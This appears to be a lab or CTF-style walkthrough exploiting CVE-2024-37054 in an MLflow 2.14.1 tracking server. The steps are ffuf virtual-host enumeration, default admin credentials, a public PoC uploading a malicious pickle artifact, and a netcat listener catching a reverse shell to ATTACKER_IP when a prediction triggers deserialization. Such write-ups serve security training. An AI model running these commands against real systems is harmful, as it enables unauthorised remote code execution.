# MLflow model artifact deserialization (CVE-2024-37054)

## Identify the tracking service and application workflow

Enumerate virtual hosts and inspect the application that creates and uses models. In the observed path, a `models` virtual host returned HTTP 401, and its authentication response identified MLflow:

```bash
ffuf -r -fs BASELINE_SIZE -w /usr/share/seclists/Discovery/DNS/subdomains-top1million-5000.txt:FUZZ -u http://TARGET -H "Host: FUZZ.TARGET"
```

```text
models  [Status: 401, Size: 137, Words: 11, Lines: 1]
You are not authenticated. Please see https://www.mlflow.org/docs/latest/auth/index.html#authenticating-to-mlflow on how to authenticate.
```

The web application accepted a training CSV, registered a model, then used that model when a resume CSV was submitted for prediction. The registration response exposed the model name and version:

```json
{"message":"Model trained and registered successfully","registered_model":"USER-ID-model","model_info":{"version":"1"},"status":"success"}
```

The MLflow UI showed version `2.14.1`. In this observed run, `admin:password` authenticated to the tracking UI.

## Upload the artifact and trigger server-side loading

The successful path used the [CVE-2024-37054 PoC](https://github.com/ben-slates/CVE-2024-37054) with credentials for both the application and MLflow. It registered a model through the application, found the corresponding MLflow run, uploaded a malicious pickle artifact, and invoked the application's prediction workflow to load it:

```bash
nc -nlvp 80
python3 poc.py http://APP_HOST http://MLFLOW_HOST --app-username APP_USER --app-password APP_PASSWORD --mlflow-creds MLFLOW_USER:MLFLOW_PASSWORD ATTACKER_IP 80
```

Useful output from the successful invocation:

```text
[+] Authentication successful
[+] Model registered: USER-ID-model (v3)
[+] Found run: 6b1356f67be9465386ee89f9fbfcb811
[+] Payload uploaded successfully (252 bytes)
[*] Triggering deserialization via prediction...
[+] Request timed out - shell should be connected!
```

The listener received a connection from the target host and a shell as the web-service account. The connection verified server-side execution:

```text
listening on [any] 80 ...
connect to [ATTACKER_IP] from (UNKNOWN) [TARGET_IP] 33914
svcweb@TARGET:/var/www/APP$
```

The application prediction request was the trigger that loaded the uploaded artifact on the target.

**Reference:** [GitHub advisory for CVE-2024-37054](https://github.com/advisories/GHSA-ghv6-9r9j-wh4j).
